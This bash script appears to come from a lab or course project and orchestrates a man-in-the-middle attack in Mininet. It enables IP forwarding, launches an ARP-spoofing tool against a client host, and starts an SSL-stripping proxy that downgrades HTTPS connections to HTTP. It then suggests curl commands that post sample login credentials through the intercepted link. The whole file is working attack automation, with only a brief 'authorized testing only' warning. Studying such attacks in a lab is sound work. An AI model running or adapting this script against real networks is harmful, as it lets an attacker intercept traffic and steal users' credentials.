#!/bin/bash
#
# Orchestration script for complete SSL Stripping attack
# Runs ARP spoofing and SSL stripping in Mininet environment
#

set -e  # Exit on error

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

# Project root directory
PROJECT_ROOT="$(cd "$(dirname "$0")/.." && pwd)"
cd "$PROJECT_ROOT"

# Configuration
CLIENT_IP="10.0.0.2"
SERVER_IP="10.0.0.1"
ATTACKER_IP="10.0.0.3"

echo -e "${GREEN}"
echo "=========================================================================="
echo "SSL STRIPPING ATTACK - ORCHESTRATION SCRIPT"
echo "=========================================================================="
echo -e "${NC}"
echo ""
echo "Network Configuration:"
echo "  Client (Victim): $CLIENT_IP"
echo "  Server (Target): $SERVER_IP"
echo "  Attacker (MiTM): $ATTACKER_IP"
echo ""
echo -e "${YELLOW}WARNING: This is for authorized testing only!${NC}"
echo ""

# Check if running as root
if [ "$EUID" -ne 0 ]; then
    echo -e "${RED}[!] This script must be run as root (use sudo)${NC}"
    exit 1
fi

# Cleanup function
cleanup() {
    echo ""
    echo -e "${YELLOW}[*] Cleaning up...${NC}"

    # Kill background processes
    if [ ! -z "$ARP_PID" ]; then
        kill $ARP_PID 2>/dev/null || true
        echo -e "${GREEN}[+] Stopped ARP spoofing${NC}"
    fi

    if [ ! -z "$SSL_PID" ]; then
        kill $SSL_PID 2>/dev/null || true
        echo -e "${GREEN}[+] Stopped SSL stripping${NC}"
    fi

    # Cleanup iptables
    iptables -t nat -F 2>/dev/null || true

    # Disable IP forwarding
    echo 0 > /proc/sys/net/ipv4/ip_forward 2>/dev/null || true

    echo -e "${GREEN}[+] Cleanup completed${NC}"
}

# Register cleanup on exit
trap cleanup EXIT INT TERM

# Phase 1: Verify environment
echo -e "${CYAN}[Phase 1/5] Verifying environment...${NC}"
echo ""

# Check Python dependencies
if ! python3 -c "import scapy" 2>/dev/null; then
    echo -e "${RED}[-] Scapy not installed. Run: sudo bash scripts/setup_environment.sh${NC}"
    exit 1
fi

if ! python3 -c "import flask" 2>/dev/null; then
    echo -e "${RED}[-] Flask not installed. Run: sudo bash scripts/setup_environment.sh${NC}"
    exit 1
fi

# Check for sslstrip (optional - we have Python fallback)
if ! command -v sslstrip &> /dev/null; then
    echo -e "${YELLOW}[!] sslstrip not found - will use Python fallback (this is OK!)${NC}"
else
    echo -e "${GREEN}[+] sslstrip found${NC}"
fi

echo -e "${GREEN}[+] Environment verified${NC}"
echo ""

# Phase 2: Start HTTPS server (if not running in Mininet)
echo -e "${CYAN}[Phase 2/5] Checking HTTPS server...${NC}"
echo ""

# This check works when run inside Mininet
if ip addr show | grep -q "$SERVER_IP"; then
    echo -e "${YELLOW}[*] Starting HTTPS server on this host...${NC}"
    python3 src/https_server.py --host 0.0.0.0 > /tmp/https_server.log 2>&1 &
    SERVER_PID=$!
    sleep 2

    if ps -p $SERVER_PID > /dev/null; then
        echo -e "${GREEN}[+] HTTPS server started (PID: $SERVER_PID)${NC}"
    else
        echo -e "${YELLOW}[!] HTTPS server may not have started${NC}"
    fi
else
    echo -e "${YELLOW}[*] Not on server host, assuming server is running elsewhere${NC}"
fi

echo ""

# Phase 3: Enable IP forwarding and configure attacker
echo -e "${CYAN}[Phase 3/5] Configuring attacker host...${NC}"
echo ""

# Check if we're on the attacker host
if ip addr show | grep -q "$ATTACKER_IP"; then
    echo -e "${YELLOW}[*] Configuring this host as attacker...${NC}"

    # Enable IP forwarding
    echo 1 > /proc/sys/net/ipv4/ip_forward
    echo -e "${GREEN}[+] IP forwarding enabled${NC}"

    # Disable ICMP redirects
    sysctl -w net.ipv4.conf.all.send_redirects=0 > /dev/null 2>&1
    echo -e "${GREEN}[+] ICMP redirects disabled${NC}"
else
    echo -e "${YELLOW}[*] Not on attacker host, skipping attacker configuration${NC}"
fi

echo ""

# Phase 4: Start ARP spoofing
echo -e "${CYAN}[Phase 4/5] Starting ARP spoofing...${NC}"
echo ""

if ip addr show | grep -q "$ATTACKER_IP"; then
    echo -e "${YELLOW}[*] Launching ARP spoofing...${NC}"

    python3 src/arp_spoof.py \
        --target $CLIENT_IP \
        --gateway $SERVER_IP \
        --quiet \
        > /tmp/arp_spoof.log 2>&1 &

    ARP_PID=$!

    sleep 3

    if ps -p $ARP_PID > /dev/null; then
        echo -e "${GREEN}[+] ARP spoofing active (PID: $ARP_PID)${NC}"
        echo -e "${GREEN}[+] Client's traffic is now routed through attacker${NC}"
    else
        echo -e "${RED}[-] ARP spoofing failed to start${NC}"
        echo -e "${YELLOW}[*] Check /tmp/arp_spoof.log for details${NC}"
        exit 1
    fi
else
    echo -e "${YELLOW}[!] Not on attacker host. Cannot start ARP spoofing.${NC}"
    echo -e "${YELLOW}[!] Run this script on the attacker host in Mininet:${NC}"
    echo -e "${YELLOW}    mininet> attacker bash scripts/run_attack.sh${NC}"
    exit 1
fi

echo ""

# Phase 5: Start SSL stripping
echo -e "${CYAN}[Phase 5/5] Starting SSL stripping...${NC}"
echo ""

echo -e "${YELLOW}[*] Launching SSL stripping proxy...${NC}"

python3 src/ssl_strip_wrapper.py \
    > /tmp/ssl_strip.log 2>&1 &

SSL_PID=$!

sleep 3

if ps -p $SSL_PID > /dev/null; then
    echo -e "${GREEN}[+] SSL stripping active (PID: $SSL_PID)${NC}"
    echo -e "${GREEN}[+] HTTPS connections will be downgraded to HTTP${NC}"
else
    echo -e "${RED}[-] SSL stripping failed to start${NC}"
    echo -e "${YELLOW}[*] Check /tmp/ssl_strip.log for details${NC}"
    exit 1
fi

echo ""

# Attack is now running
echo -e "${GREEN}"
echo "=========================================================================="
echo "ATTACK IS NOW ACTIVE!"
echo "=========================================================================="
echo -e "${NC}"
echo ""
echo "Status:"
echo "  ✓ ARP spoofing:   Active (PID: $ARP_PID)"
echo "  ✓ SSL stripping:  Active (PID: $SSL_PID)"
echo ""
echo "Log files:"
echo "  - ARP spoofing:   /tmp/arp_spoof.log"
echo "  - SSL stripping:  /tmp/ssl_strip.log"
echo "  - HTTPS server:   /tmp/https_server.log"
echo "  - Attack log:     results/logs/attack.log"
echo ""
echo -e "${CYAN}Testing the attack:${NC}"
echo ""
echo "From the CLIENT host, run:"
echo "  curl http://$SERVER_IP/"
echo "  curl -k https://$SERVER_IP/"
echo "  curl http://$SERVER_IP/login"
echo ""
echo "Or test with credentials:"
echo "  curl -X POST http://$SERVER_IP/login \\"
echo "    -d 'username=admin&password=password123'"
echo ""
echo -e "${YELLOW}Press Ctrl+C to stop the attack${NC}"
echo ""

# Monitor logs
echo -e "${CYAN}Monitoring activity (Ctrl+C to stop)...${NC}"
echo ""

# Tail the SSL strip log to show activity
tail -f /tmp/ssl_strip.log 2>/dev/null || tail -f /tmp/arp_spoof.log 2>/dev/null || {
    echo "Waiting for activity..."
    wait
}
